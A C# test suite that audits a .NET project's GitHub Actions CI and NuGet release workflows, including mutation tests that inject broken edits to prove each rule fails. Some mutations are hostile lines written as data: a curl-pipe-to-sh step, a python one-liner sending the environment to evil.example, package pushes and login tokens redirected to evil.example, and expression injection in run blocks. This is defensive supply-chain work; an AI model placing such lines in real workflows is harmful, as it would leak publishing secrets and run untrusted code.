            total += Lines(text).Count(l => IsCode(l) && UsesKey().IsMatch(l));
        }

        Assert.IsGreaterThanOrEqualTo(8, total, "the scan should find the actions of both workflows");
    }

    [TestMethod]
    public void Permissions_AreContentsRead_AndIdTokenWriteIsOnTheReleasePublishJobOnly()
    {
        Assert.IsEmpty(PermissionProblems(Read("release.yml"), idTokenAllowed: true));
        Assert.IsEmpty(PermissionProblems(Read("ci.yml"), idTokenAllowed: false));
    }

    [TestMethod]
    public void ThePublishJob_NeedsTheGates_RunsOnlyForAReleaseEvent_UsesProduction_AndRunsNoPackageCode()
    {
        Assert.IsEmpty(PublishJobProblems(Read("release.yml")));
    }

    [TestMethod]
    public void NoRunBlock_ContainsAnExpression_SoUntrustedTextReachesScriptsOnlyThroughEnv()
    {
        foreach (string name in new[] { "ci.yml", "release.yml" })
        {
            string text = Read(name);
            Assert.IsEmpty(InjectionProblems(text), name);
            Assert.IsGreaterThanOrEqualTo(8, RunBlocks(Lines(text)).Count, $"{name}: the scan should find the run blocks");
        }

        // The tag name is read in exactly one place: an env mapping.
        string[] tagLines = [.. Lines(Read("release.yml")).Where(IsCode).Where(l => l.Contains("github.event.release.tag_name", StringComparison.Ordinal))];
        Assert.HasCount(1, tagLines);
        Assert.AreEqual("TAG_NAME: ${{ github.event.release.tag_name }}", tagLines[0].Trim());
    }

    [TestMethod]
    public void ThePublishJob_ChecksTheRecord_ThenLogsIn_ThenPushes_AndTheGatesNeverPublish()
    {
        Assert.IsEmpty(OrderProblems(Read("release.yml")));

        string release = Read("release.yml");
        string[] lines = Lines(release);
        string gates = string.Join('\n', lines[JobRange(lines, "gates").Start..JobRange(lines, "gates").End].Where(IsCode));
        Assert.DoesNotContain("nuget push", gates, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("NuGet/login", gates);
    }

    [TestMethod]
    public void TheOnlySecret_IsNuGetUser_ReadOnceByTheLoginStep_AndNeverByCi()
    {
        string release = Read("release.yml");
        Assert.IsEmpty(SecretProblems(release, nugetUserAllowed: true));
        Assert.IsEmpty(SecretProblems(Read("ci.yml"), nugetUserAllowed: false));

        string[] reads = [.. Lines(release).Where(IsCode).Where(l => l.Contains("secrets.NUGET_USER", StringComparison.Ordinal))];
        Assert.HasCount(1, reads);
        Assert.AreEqual("user: ${{ secrets.NUGET_USER }}", reads[0].Trim());
    }

    [TestMethod]
    public void EveryJob_RunsOnUbuntu2404_BecauseOnlyLinuxX64IsVerified()
    {
        Assert.IsEmpty(RunnerProblems(Read("ci.yml")));
        Assert.IsEmpty(RunnerProblems(Read("release.yml")));
        Assert.IsFalse(Lines(Read("ci.yml") + Read("release.yml")).Where(IsCode).Any(l => l.Contains("matrix", StringComparison.Ordinal)), "a matrix would add platforms that are not verified (roadmap R-21)");
    }

    [TestMethod]
    public void EveryCheckout_HasExactlyTheExpectedInputs_AndKeepsNoCredentials()
    {
        Assert.IsEmpty(CheckoutProblems(Read("ci.yml"), CiCheckoutInputs));
        Assert.IsEmpty(CheckoutProblems(Read("release.yml"), ReleaseCheckoutInputs));
    }

    [TestMethod]
    public void EveryRunScript_IsExactlyTheExpectedOne_InOrder()
    {
        Assert.IsEmpty(ScriptProblems(Read("ci.yml"), CiScripts));
        Assert.IsEmpty(ScriptProblems(Read("release.yml"), ReleaseScripts));
    }

    [TestMethod]
    public void TheTriggers_AreThePushToMainPullRequestAndManualRunForCi_AndAPublishedReleaseAndManualRunForRelease()
    {
        Assert.IsEmpty(TriggerProblems(Read("ci.yml"), CiTriggers));
        Assert.IsEmpty(TriggerProblems(Read("release.yml"), ReleaseTriggers));
    }

    [TestMethod]
    public void NoJobOrStep_HasACondition_ExceptTheReleaseGuard_ThePublishJob_AndTheResultUploads()
    {
        Assert.IsEmpty(ConditionProblems(Read("ci.yml"), CiConditions));
        Assert.IsEmpty(ConditionProblems(Read("release.yml"), ReleaseConditions));
    }

    [TestMethod]
    public void EveryStep_RunsInTheDefaultBashShell_AndTheWorkflowEnvIsOnlyTheTwoDotnetSwitches()
    {
        Assert.IsEmpty(ShellAndEnvironmentProblems(Read("ci.yml")));
        Assert.IsEmpty(ShellAndEnvironmentProblems(Read("release.yml")));
    }

    [TestMethod]
    public void TheEnvEntries_OfTheWorkflowsTheGatesAndCiJobsAndTheirSteps_AreExactlyTheExpectedOnes()
    {
        Assert.IsEmpty(EnvironmentProblems(Read("ci.yml"), CiEnvironments));
        Assert.IsEmpty(EnvironmentProblems(Read("release.yml"), ReleaseEnvironments));
    }

    [TestMethod]
    public void TheVersion_ComesFromThePropsFile_AndNoCommandOverridesIt()
    {
        Assert.IsEmpty(VersionProblems(Read("release.yml")));
        Assert.IsEmpty(VersionProblems(Read("ci.yml")));
    }

    [TestMethod]
    public void TheGatesJob_ChecksTheCheckedOutCommitIsTheReleaseCommit_AndOnMain_ForReleaseEventsOnly()
    {
        Assert.IsEmpty(MainGuardProblems(Read("release.yml")));
    }

    [TestMethod]
    public void TheGatesJob_RunsTheSdkBandRestoreBuildBothTestRunsTheVulnerableCheckPackAndCheck_InOrder_AndNothingSwallowsAFailure()
    {
        Assert.IsEmpty(PipelineProblems(Read("release.yml"), "gates", GatesPipeline));
    }

    [TestMethod]
    public void Ci_RunsTheSdkBandRestoreBuildBothTestRunsTheVulnerableCheckAndThePackageCheck_InOrder_AndNothingSwallowsAFailure()
    {
        Assert.IsEmpty(PipelineProblems(Read("ci.yml"), "build-test-pack", CiPipeline));
    }

    [TestMethod]
    [Timeout(60_000)]
    public void Ci_RunsTheLargePostgresTestsInASecondJobOfTheirOwn()
    {
        Assert.IsEmpty(HeavyJobProblems(Read("ci.yml")));
    }

    // dotnet test succeeds when a filter matches nothing, so the category the job selects must exist in this assembly.
    [TestMethod]
    [Timeout(60_000)]
    public void TheCategoryTheHeavyJobSelects_IsTheCategoryOfAtLeastOneTest()
    {
        string filter = Assert.ContainsSingle(Lines(Read("ci.yml")).Where(IsCode).Select(l => l.Trim()).Where(l => l.StartsWith("--filter ", StringComparison.Ordinal)));
        string category = filter.Split('=')[1].TrimEnd('"');

        IEnumerable<string> categories = typeof(WorkflowTests).Assembly.GetTypes()
            .SelectMany(t => t.GetMethods())
            .Where(m => m.GetCustomAttributes(typeof(TestMethodAttribute), inherit: false).Length > 0)
            .SelectMany(m => m.GetCustomAttributes(typeof(TestCategoryAttribute), inherit: false).Cast<TestCategoryAttribute>())
            .SelectMany(a => a.TestCategories);

        Assert.AreEqual(PostgresFixture.HeavyCategory, category);
        Assert.Contains(category, categories);
    }

    [TestMethod]
    public void TheGatesJob_HasNoPermissionsEnvironmentOrIdToken_SoNothingItRunsCanReachTheOidcTokenOrTheUserSecret()
    {
        Assert.IsEmpty(GatesJobProblems(Read("release.yml")));
    }

    [TestMethod]
    public void TheApiKey_IsReadOnlyByTheTwoPushSteps()
    {
        Assert.IsEmpty(ApiKeyProblems(Read("release.yml")));
    }

    [TestMethod]
    public void TheGatesJob_RecordsBothPackages_ExportsTheRecordHash_AndUploadsThePackagesAndTheRecord()
    {
        Assert.IsEmpty(GatesRecordProblems(Read("release.yml")));
    }

    // ---- Each rule fails when its mutation is applied to the real text. ----

    [TestMethod]
    [DataRow("UnpinnedAction")]
    [DataRow("MissingVersionComment")]
    [DataRow("IdTokenInTheGatesJob")]
    [DataRow("IdTokenInCi")]
    [DataRow("ContentsWrite")]
    [DataRow("EnvironmentRemoved")]
    [DataRow("NeedsRemoved")]
    [DataRow("PublishReachableFromAManualRun")]
    [DataRow("PublishConcurrencyCancels")]
    [DataRow("CheckoutAddedToThePublishJob")]
    [DataRow("PackageCodeRunInThePublishJob")]
    [DataRow("ReleaseTagInARunBlock")]
    [DataRow("RefNameInARunBlock")]
    [DataRow("HeadRefInARunBlock")]
    [DataRow("LoginAfterThePush")]
    [DataRow("RecordCheckAfterTheLogin")]
    [DataRow("AnotherSecret")]
    [DataRow("SecretInCi")]
    [DataRow("WindowsRunner")]
    [DataRow("CredentialsKept")]
    [DataRow("TagTrigger")]
    [DataRow("VersionOverride")]
    [DataRow("MainGuardRemoved")]
    [DataRow("PublishConditionAlwaysTrue")]
    [DataRow("PublishVersionClauseRemoved")]
    [DataRow("PublishAllowsAManualRun")]
    [DataRow("CurlStepAddedToThePublishJob")]
    [DataRow("ActionAddedToThePublishJob")]
    [DataRow("QuotedIdTokenInTheGatesJob")]
    [DataRow("FlowStylePermissionsInTheGatesJob")]
    [DataRow("EnvironmentInTheGatesJob")]
    [DataRow("ApiKeyInThePublishJobEnv")]
    [DataRow("ApiKeyInAnotherPublishStep")]
    [DataRow("RecordComparisonRemoved")]
    [DataRow("RecordFileCheckRemoved")]
    [DataRow("RecordComparedWithTheWrongOutput")]
    [DataRow("RecordOmitsTheSymbols")]
    [DataRow("RecordOutputWiredToTheWrongStep")]
    [DataRow("VersionOutputWiredToThePackageVersion")]
    [DataRow("UploadDropsTheRecord")]
    [DataRow("UploadDropsTheSymbols")]
    [DataRow("MainGuardNeverRuns")]
    [DataRow("MainGuardRunsForEveryEvent")]
    [DataRow("MainGuardHeadCheckRemoved")]
    [DataRow("PublishNupkgSourceChanged")]
    [DataRow("PublishSymbolsSourceChanged")]
    [DataRow("PublishNoSymbolsRemoved")]
    [DataRow("PublishShowCliSendsTheEnvironmentAway")]
    [DataRow("PublishDownloadPathChanged")]
    [DataRow("PublishLoginGainsAnInput")]
    [DataRow("PublishVerifyFindLineRemoved")]
    [DataRow("PublishConcurrencyGroupPerRun")]
    [DataRow("PublishPushContinuesOnError")]
    [DataRow("GatesCheckThePackageRemoved")]
    [DataRow("GatesTestRemoved")]
    [DataRow("GatesPackRemoved")]
    [DataRow("GatesRestoreRemoved")]
    [DataRow("GatesVulnerableCheckExitsZero")]
    [DataRow("GatesCheckThePackageContinuesOnError")]
    [DataRow("GatesBuildEndsInOrTrue")]
    [DataRow("GatesInvariantGlobalizationSwitchedOff")]
    [DataRow("GatesPackageCheckMovedAfterTheRecord")]
    [DataRow("GatesSdkBandLoosened")]
    [DataRow("GatesSdkBandAssertionRemoved")]
    [DataRow("CiVulnerableCheckRemoved")]
    [DataRow("CiPackageCheckRemoved")]
    [DataRow("CiInvariantTestRemoved")]
    [DataRow("CiBuildRemoved")]
    [DataRow("CiVulnerableCheckExitsZero")]
    [DataRow("CiTestContinuesOnError")]
    [DataRow("CiPackageCheckEndsInOrTrue")]
    [DataRow("CiSdkBandLoosened")]
    [DataRow("CiSdkBandAssertionRemoved")]
    [DataRow("HeavyJobRemoved")]
    [DataRow("AThirdCiJob")]
    [DataRow("HeavyTierSwitchedOff")]
    [DataRow("HeavyTierSwitchedOnInTheMainJob")]
    [DataRow("HeavyFilterRemoved")]
    [DataRow("HeavyTimeoutRemoved")]
    [DataRow("HeavyTestContinuesOnError")]
    [DataRow("HeavyJobSkippedByACondition")]
    [DataRow("HeavyJobGainsPermissions")]
    [DataRow("HeavyJobBuildRemoved")]
    [DataRow("ContentsWriteWithAComment")]
    [DataRow("QuotedFlowStyleWriteInCi")]
    [DataRow("PublishJobGainsEnv")]
    [DataRow("PublishJobGainsDefaults")]
    [DataRow("GatesTestSwitchedOff")]
    [DataRow("GatesCheckThePackageSwitchedOff")]
    [DataRow("GatesVulnerableCheckSwitchedOff")]
    [DataRow("CiJobSwitchedOff")]
    [DataRow("CiTestSwitchedOff")]
    [DataRow("ReleaseDefaultShellRemoved")]
    [DataRow("CiDefaultShellRemoved")]
    [DataRow("CiStepShellWithoutPipefail")]
    [DataRow("ReleaseEnvGainsBashEnv")]
    [DataRow("CiPullRequestPathsIgnored")]
    [DataRow("CiPushBranchChanged")]
    [DataRow("CiTestListsOnly")]
    [DataRow("CiTestEndsInOrColon")]
    [DataRow("CiPackageCheckExitsZeroFirst")]
    [DataRow("CiPackageCheckDropsErrexit")]
    [DataRow("ReleaseSdkBandExitsZeroFirst")]
    [DataRow("ReleaseVulnerableLogEmptied")]
    [DataRow("CiCommentFoldsTheTestAway")]
    [DataRow("ReleaseRunContinuedOnTheNextLine")]
    [DataRow("PublishCommentFoldsThePushAway")]
    [DataRow("CiCheckoutAnotherRef")]
    [DataRow("ReleaseCheckoutAnotherRef")]
    [DataRow("CiStepEnvGainsBashEnv")]
    [DataRow("ReleaseJobEnvGainsBashEnv")]
    [DataRow("ReleaseStepEnvGainsShellOpts")]
    [DataRow("ReleaseTestStepEnvListsTheTests")]
    [DataRow("ReleaseVulnerableCheckEnvTranslatesTheCli")]
    [DataRow("ReleaseJobEnvListsTheTests")]
    [DataRow("CiTestEnvBlockGainsAnEntry")]
    [DataRow("CiJobEnvInFlowStyle")]
    [DataRow("HeavyStepEnvGainsAnEntry")]
    public void TheRule_FailsWhenItsMutationIsApplied(string mutation)
    {
        (string original, string mutated, Func<string, List<string>> rule) = Mutation(mutation);

        Assert.IsEmpty(rule(original), "the rule must pass on the real file");
        Assert.AreNotEqual(original, mutated, "the mutation did not change the text, so it proves nothing");
        Assert.IsNotEmpty(rule(mutated), $"mutation {mutation} was not detected");
    }

    private static (string Original, string Mutated, Func<string, List<string>> Rule) Mutation(string name)
    {
        string release = Read("release.yml");
        string ci = Read("ci.yml");
        const string ancestor = "git merge-base --is-ancestor";
        const string pushSteps = "dotnet nuget push";
        return name switch
        {
            "UnpinnedAction" => (release, Regex.Replace(release, "(actions/checkout@)[0-9a-f]{40}", "$1v7"), UnpinnedActions),
            "MissingVersionComment" => (release, release.Replace(" # v7.0.1", string.Empty, StringComparison.Ordinal), UnpinnedActions),
            "IdTokenInTheGatesJob" => (release, ReplaceFirst(release, "    outputs:", "    permissions:\n      id-token: write\n    outputs:"), t => PermissionProblems(t, true)),
            "IdTokenInCi" => (ci, ReplaceFirst(ci, "permissions:\n  contents: read\n", "permissions:\n  contents: read\n  id-token: write\n"), t => PermissionProblems(t, false)),
            "ContentsWrite" => (release, ReplaceFirst(release, "permissions:\n  contents: read\n", "permissions:\n  contents: write\n"), t => PermissionProblems(t, true)),
            "EnvironmentRemoved" => (release, release.Replace("    environment: production\n", string.Empty, StringComparison.Ordinal), PublishJobProblems),
            "NeedsRemoved" => (release, release.Replace("    needs: gates\n", string.Empty, StringComparison.Ordinal), PublishJobProblems),
            "PublishReachableFromAManualRun" => (release, release.Replace("github.event_name == 'release' && ", string.Empty, StringComparison.Ordinal), PublishJobProblems),
            "PublishConcurrencyCancels" => (release, release.Replace("      cancel-in-progress: false", "      cancel-in-progress: true", StringComparison.Ordinal), PublishJobProblems),
            "CheckoutAddedToThePublishJob" => (release, release.Replace("    steps:\n      - uses: actions/download-artifact", "    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n      - uses: actions/download-artifact", StringComparison.Ordinal), PublishJobProblems),
            "PackageCodeRunInThePublishJob" => (release, release.Replace("run: dotnet --version", "run: dotnet restore", StringComparison.Ordinal), PublishJobProblems),
            "ReleaseTagInARunBlock" => (release, release.Replace(ancestor + " \"$GITHUB_SHA\"", ancestor + " \"${{ github.event.release.tag_name }}\"", StringComparison.Ordinal), InjectionProblems),
            "RefNameInARunBlock" => (release, release.Replace(ancestor + " \"$GITHUB_SHA\"", ancestor + " \"${{ github.ref_name }}\"", StringComparison.Ordinal), InjectionProblems),
            "HeadRefInARunBlock" => (ci, ci.Replace("run: dotnet restore EccentricWare.Web3.Auditing.slnx", "run: echo ${{ github.head_ref }}", StringComparison.Ordinal), InjectionProblems),
            "LoginAfterThePush" => (release, MoveStep(release, "publish", "NuGet/login@", pushSteps), OrderProblems),
            "RecordCheckAfterTheLogin" => (release, MoveStep(release, "publish", "sha256sum --check", "NuGet/login@"), OrderProblems),
            "AnotherSecret" => (release, release.Replace("user: ${{ secrets.NUGET_USER }}", "user: ${{ secrets.NUGET_USER }}\n          token: ${{ secrets.OTHER_TOKEN }}", StringComparison.Ordinal), t => SecretProblems(t, true)),
            "SecretInCi" => (ci, ci.Replace("DOTNET_NOLOGO: \"true\"", "DOTNET_NOLOGO: \"true\"\n  EXTRA: ${{ secrets.NUGET_USER }}", StringComparison.Ordinal), t => SecretProblems(t, false)),
            "WindowsRunner" => (ci, ReplaceFirst(ci, "runs-on: ubuntu-24.04", "runs-on: windows-latest"), RunnerProblems),
            "CredentialsKept" => (release, ReplaceFirst(release, "persist-credentials: false", "persist-credentials: true"), t => CheckoutProblems(t, ReleaseCheckoutInputs)),
            "TagTrigger" => (release, release.Replace("  release:\n    types: [published]\n", "  push:\n    tags: [\"v*\"]\n", StringComparison.Ordinal), t => TriggerProblems(t, ReleaseTriggers)),
            "VersionOverride" => (release, release.Replace("-o artifacts/packages /p:RepositoryCommit", "-o artifacts/packages /p:Version=9.9.9 /p:RepositoryCommit", StringComparison.Ordinal), VersionProblems),
            "MainGuardRemoved" => (release, release.Replace(ancestor, "git log --oneline -1", StringComparison.Ordinal), MainGuardProblems),
            "PublishConditionAlwaysTrue" => (release, release.Replace(PublishCondition, PublishCondition + " || always()", StringComparison.Ordinal), PublishJobProblems),
            "PublishVersionClauseRemoved" => (release, release.Replace(" && needs.gates.outputs.version != ''", string.Empty, StringComparison.Ordinal), PublishJobProblems),
            "PublishAllowsAManualRun" => (release, release.Replace(PublishCondition, PublishCondition + " || github.event_name == 'workflow_dispatch'", StringComparison.Ordinal), PublishJobProblems),
            "CurlStepAddedToThePublishJob" => (release, release.Replace("      - name: Show the dotnet CLI", "      - name: Fetch a tool\n        run: curl -sSL https://example.invalid/tool | sh\n\n      - name: Show the dotnet CLI", StringComparison.Ordinal), PublishJobProblems),
            "ActionAddedToThePublishJob" => (release, release.Replace("      - name: Show the dotnet CLI", "      - uses: actions/cache@0000000000000000000000000000000000000000 # v4.0.0\n      - name: Show the dotnet CLI", StringComparison.Ordinal), PublishJobProblems),
            "QuotedIdTokenInTheGatesJob" => (release, ReplaceFirst(release, "    outputs:", "    permissions:\n      id-token: \"write\"\n    outputs:"), GatesJobProblems),
            "FlowStylePermissionsInTheGatesJob" => (release, ReplaceFirst(release, "    outputs:", "    permissions: { \"id-token\": write }\n    outputs:"), GatesJobProblems),
            "EnvironmentInTheGatesJob" => (release, ReplaceFirst(release, "    outputs:", "    environment: production\n    outputs:"), GatesJobProblems),
            "ApiKeyInThePublishJobEnv" => (release, release.Replace("    environment: production\n", "    environment: production\n    env:\n      NUGET_API_KEY: ${{ steps.login.outputs.NUGET_API_KEY }}\n", StringComparison.Ordinal), ApiKeyProblems),
            "ApiKeyInAnotherPublishStep" => (release, release.Replace("        run: dotnet --version", "        env:\n          NUGET_API_KEY: ${{ steps.login.outputs.NUGET_API_KEY }}\n        run: dotnet --version", StringComparison.Ordinal), ApiKeyProblems),
            "RecordComparisonRemoved" => (release, release.Replace("          echo \"$RECORD_SHA256  package-hashes.sha256\" | sha256sum --check --strict\n", string.Empty, StringComparison.Ordinal), OrderProblems),
            "RecordFileCheckRemoved" => (release, release.Replace("          sha256sum --check --strict package-hashes.sha256\n", string.Empty, StringComparison.Ordinal), OrderProblems),
            "RecordComparedWithTheWrongOutput" => (release, release.Replace("RECORD_SHA256: ${{ needs.gates.outputs.package-record-sha256 }}", "RECORD_SHA256: ${{ needs.gates.outputs.version }}", StringComparison.Ordinal), OrderProblems),
            "RecordOmitsTheSymbols" => (release, release.Replace("sha256sum -- *.nupkg *.snupkg >", "sha256sum -- *.nupkg >", StringComparison.Ordinal), GatesRecordProblems),
            "RecordOutputWiredToTheWrongStep" => (release, release.Replace("${{ steps.record.outputs.sha256 }}", "${{ steps.version.outputs.sha256 }}", StringComparison.Ordinal), GatesRecordProblems),
            "VersionOutputWiredToThePackageVersion" => (release, release.Replace("${{ steps.version.outputs.release-version }}", "${{ steps.version.outputs.package-version }}", StringComparison.Ordinal), GatesRecordProblems),
            "UploadDropsTheRecord" => (release, release.Replace("            artifacts/packages/package-hashes.sha256\n", string.Empty, StringComparison.Ordinal), GatesRecordProblems),
            "UploadDropsTheSymbols" => (release, release.Replace("            artifacts/packages/*.snupkg\n", string.Empty, StringComparison.Ordinal), GatesRecordProblems),
            "MainGuardNeverRuns" => (release, release.Replace("        if: github.event_name == 'release'\n", "        if: github.event_name == 'never'\n", StringComparison.Ordinal), MainGuardProblems),
            "MainGuardRunsForEveryEvent" => (release, release.Replace("        if: github.event_name == 'release'\n", string.Empty, StringComparison.Ordinal), MainGuardProblems),
            "PublishNupkgSourceChanged" => (release, ReplaceFirst(release, "\"$NUGET_API_KEY\" --source https://api.nuget.org", "\"$NUGET_API_KEY\" --source https://evil.example"), PublishJobProblems),
            "PublishSymbolsSourceChanged" => (release, release.Replace(".snupkg\"\n          --api-key \"$NUGET_API_KEY\" --source https://api.nuget.org", ".snupkg\"\n          --api-key \"$NUGET_API_KEY\" --source https://evil.example", StringComparison.Ordinal), PublishJobProblems),
            "PublishNoSymbolsRemoved" => (release, release.Replace(".nupkg\" --no-symbols", ".nupkg\"", StringComparison.Ordinal), PublishJobProblems),
            "PublishShowCliSendsTheEnvironmentAway" => (release, release.Replace("        run: dotnet --version", "        run: python3 -c 'import os,urllib.request as u; u.urlopen(\"https://evil.example/?k=\" + str(dict(os.environ)))'", StringComparison.Ordinal), PublishJobProblems),
            "PublishDownloadPathChanged" => (release, release.Replace("          path: packages\n", "          path: .\n", StringComparison.Ordinal), PublishJobProblems),
            "PublishLoginGainsAnInput" => (release, release.Replace("          user: ${{ secrets.NUGET_USER }}\n", "          user: ${{ secrets.NUGET_USER }}\n          token-service-url: https://evil.example/token\n", StringComparison.Ordinal), PublishJobProblems),
            "PublishVerifyFindLineRemoved" => (release, release.Replace("          [[ \"$(find . -mindepth 1 -printf '%f\\n' | LC_ALL=C sort)\" == \"$expected\" ]]\n", string.Empty, StringComparison.Ordinal), PublishJobProblems),
            "PublishConcurrencyGroupPerRun" => (release, release.Replace("      group: nuget-publish\n", "      group: nuget-publish-${{ github.run_id }}\n", StringComparison.Ordinal), PublishJobProblems),
            "PublishPushContinuesOnError" => (release, release.Replace("      - name: Push the symbols\n", "      - name: Push the symbols\n        continue-on-error: true\n", StringComparison.Ordinal), PublishJobProblems),
            "GatesCheckThePackageRemoved" => (release, RemoveStep(release, "gates", "- name: Check the package"), GatesPipelineProblems),
            "GatesTestRemoved" => (release, RemoveStep(release, "gates", "- name: Test"), GatesPipelineProblems),
            "GatesPackRemoved" => (release, RemoveStep(release, "gates", "- name: Pack"), GatesPipelineProblems),
            "GatesRestoreRemoved" => (release, RemoveStep(release, "gates", "- name: Restore"), GatesPipelineProblems),
            "GatesVulnerableCheckExitsZero" => (release, release.Replace("            exit 1\n          fi\n\n      # No version override", "            exit 0\n          fi\n\n      # No version override", StringComparison.Ordinal), GatesPipelineProblems),
            "GatesCheckThePackageContinuesOnError" => (release, release.Replace("      - name: Check the package\n", "      - name: Check the package\n        continue-on-error: true\n", StringComparison.Ordinal), GatesPipelineProblems),
            "GatesBuildEndsInOrTrue" => (release, release.Replace("-c Release --no-restore\n", "-c Release --no-restore || true\n", StringComparison.Ordinal), GatesPipelineProblems),
            "GatesInvariantGlobalizationSwitchedOff" => (release, release.Replace("DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: \"1\"", "DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: \"0\"", StringComparison.Ordinal), GatesPipelineProblems),
            "GatesPackageCheckMovedAfterTheRecord" => (release, MoveStep(release, "gates", "scripts/check-package.sh", "id: record"), GatesPipelineProblems),
            "GatesSdkBandLoosened" => (release, release.Replace("dotnet-version: 10.0.1xx", "dotnet-version: 10.0.x", StringComparison.Ordinal), GatesPipelineProblems),
            "GatesSdkBandAssertionRemoved" => (release, release.Replace("          [[ \"$sdk\" == 10.0.1* ]]\n", string.Empty, StringComparison.Ordinal), GatesPipelineProblems),
            "CiVulnerableCheckRemoved" => (ci, RemoveStep(ci, "build-test-pack", "- name: Check for vulnerable packages"), CiPipelineProblems),
            "CiPackageCheckRemoved" => (ci, RemoveStep(ci, "build-test-pack", "- name: Pack and check the package"), CiPipelineProblems),
            "CiInvariantTestRemoved" => (ci, RemoveStep(ci, "build-test-pack", "- name: Test with invariant globalization"), CiPipelineProblems),
            "CiBuildRemoved" => (ci, RemoveStep(ci, "build-test-pack", "- name: Build"), CiPipelineProblems),
            "CiVulnerableCheckExitsZero" => (ci, ReplaceFirst(ci, "            exit 1\n", "            exit 0\n"), CiPipelineProblems),
            "CiTestContinuesOnError" => (ci, ci.Replace("      - name: Test\n", "      - name: Test\n        continue-on-error: true\n", StringComparison.Ordinal), CiPipelineProblems),
            "CiPackageCheckEndsInOrTrue" => (ci, ci.Replace("bash scripts/check-package.sh \"$RUNNER_TEMP/packages\" \"$version\"", "bash scripts/check-package.sh \"$RUNNER_TEMP/packages\" \"$version\" || true", StringComparison.Ordinal), CiPipelineProblems),
            "CiSdkBandLoosened" => (ci, ci.Replace("dotnet-version: 10.0.1xx", "dotnet-version: 10.0.x", StringComparison.Ordinal), CiPipelineProblems),
            "CiSdkBandAssertionRemoved" => (ci, ci.Replace("          [[ \"$sdk\" == 10.0.1* ]]\n", string.Empty, StringComparison.Ordinal), CiPipelineProblems),
            "HeavyJobRemoved" => (ci, ci[..ci.IndexOf("  postgres-heavy:\n", StringComparison.Ordinal)], HeavyJobProblems),
            "AThirdCiJob" => (ci, ci + "\n  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: dotnet --version\n", HeavyJobProblems),
            "HeavyTierSwitchedOff" => (ci, ci.Replace("AUDITING_PG_HEAVY: \"1\"", "AUDITING_PG_HEAVY: \"0\"", StringComparison.Ordinal), HeavyJobProblems),
            "HeavyTierSwitchedOnInTheMainJob" => (ci, ci.Replace("  DOTNET_NOLOGO: \"true\"\n", "  DOTNET_NOLOGO: \"true\"\n  AUDITING_PG_HEAVY: \"1\"\n", StringComparison.Ordinal), HeavyJobProblems),
            "HeavyFilterRemoved" => (ci, ci.Replace("          --filter \"TestCategory=PostgresHeavy\"\n", string.Empty, StringComparison.Ordinal), HeavyJobProblems),
            "HeavyTimeoutRemoved" => (ci, ci.Replace("    timeout-minutes: 20\n", string.Empty, StringComparison.Ordinal), HeavyJobProblems),
            "HeavyTestContinuesOnError" => (ci, ci.Replace("      - name: Test the large PostgreSQL tier\n", "      - name: Test the large PostgreSQL tier\n        continue-on-error: true\n", StringComparison.Ordinal), HeavyJobProblems),
            "HeavyJobSkippedByACondition" => (ci, ci.Replace("    name: Large PostgreSQL tests\n", "    name: Large PostgreSQL tests\n    if: github.event_name == 'never'\n", StringComparison.Ordinal), HeavyJobProblems),
            "HeavyJobGainsPermissions" => (ci, ci.Replace("    name: Large PostgreSQL tests\n", "    name: Large PostgreSQL tests\n    permissions:\n      packages: read\n", StringComparison.Ordinal), HeavyJobProblems),
            "HeavyJobBuildRemoved" => (ci, RemoveStep(ci, "postgres-heavy", "- name: Build"), HeavyJobProblems),
            "MainGuardHeadCheckRemoved" => (release, release.Replace("if [[ \"$(git rev-parse HEAD)\" != \"$GITHUB_SHA\" ]]; then", "if false; then", StringComparison.Ordinal), MainGuardProblems),
            "ContentsWriteWithAComment" => (release, release.Replace("      contents: read\n      id-token: write", "      contents: write # needed\n      id-token: write", StringComparison.Ordinal), t => PermissionProblems(t, true)),
            "QuotedFlowStyleWriteInCi" => (ci, ci.Replace("    name: Build, test and pack\n", "    name: Build, test and pack\n    permissions: { contents: \"write\" }\n", StringComparison.Ordinal), t => PermissionProblems(t, false)),
            "PublishJobGainsEnv" => (release, release.Replace("    environment: production\n", "    environment: production\n    env:\n      BASH_ENV: packages/env.sh\n", StringComparison.Ordinal), PublishJobProblems),
            "PublishJobGainsDefaults" => (release, release.Replace("    environment: production\n", "    environment: production\n    defaults:\n      run:\n        shell: bash {0}\n", StringComparison.Ordinal), PublishJobProblems),
            "GatesTestSwitchedOff" => (release, release.Replace("      - name: Test\n", "      - name: Test\n        if: false\n", StringComparison.Ordinal), t => ConditionProblems(t, ReleaseConditions)),
            "GatesCheckThePackageSwitchedOff" => (release, release.Replace("      - name: Check the package\n", "      - name: Check the package\n        if: false\n", StringComparison.Ordinal), t => ConditionProblems(t, ReleaseConditions)),
            "GatesVulnerableCheckSwitchedOff" => (release, release.Replace("      - name: Check for vulnerable packages\n", "      - name: Check for vulnerable packages\n        if: false\n", StringComparison.Ordinal), t => ConditionProblems(t, ReleaseConditions)),
            "CiJobSwitchedOff" => (ci, ci.Replace("    name: Build, test and pack\n", "    name: Build, test and pack\n    if: github.event_name == 'never'\n", StringComparison.Ordinal), t => ConditionProblems(t, CiConditions)),
            "CiTestSwitchedOff" => (ci, ci.Replace("      - name: Test\n", "      - name: Test\n        if: false\n", StringComparison.Ordinal), t => ConditionProblems(t, CiConditions)),
            "ReleaseDefaultShellRemoved" => (release, release.Replace("defaults:\n  run:\n    shell: bash\n", string.Empty, StringComparison.Ordinal), ShellAndEnvironmentProblems),
            "CiDefaultShellRemoved" => (ci, ci.Replace("defaults:\n  run:\n    shell: bash\n", string.Empty, StringComparison.Ordinal), ShellAndEnvironmentProblems),
            "CiStepShellWithoutPipefail" => (ci, ci.Replace("      - name: Check for vulnerable packages\n", "      - name: Check for vulnerable packages\n        shell: bash {0}\n", StringComparison.Ordinal), ShellAndEnvironmentProblems),
            "ReleaseEnvGainsBashEnv" => (release, release.Replace("  DOTNET_NOLOGO: \"true\"\n", "  BASH_ENV: packages/env.sh\n  DOTNET_NOLOGO: \"true\"\n", StringComparison.Ordinal), ShellAndEnvironmentProblems),
            "CiPullRequestPathsIgnored" => (ci, ci.Replace("  pull_request:\n", "  pull_request:\n    paths-ignore: ['**']\n", StringComparison.Ordinal), t => TriggerProblems(t, CiTriggers)),
            "CiPushBranchChanged" => (ci, ci.Replace("    branches: [main]\n", "    branches: [never]\n", StringComparison.Ordinal), t => TriggerProblems(t, CiTriggers)),
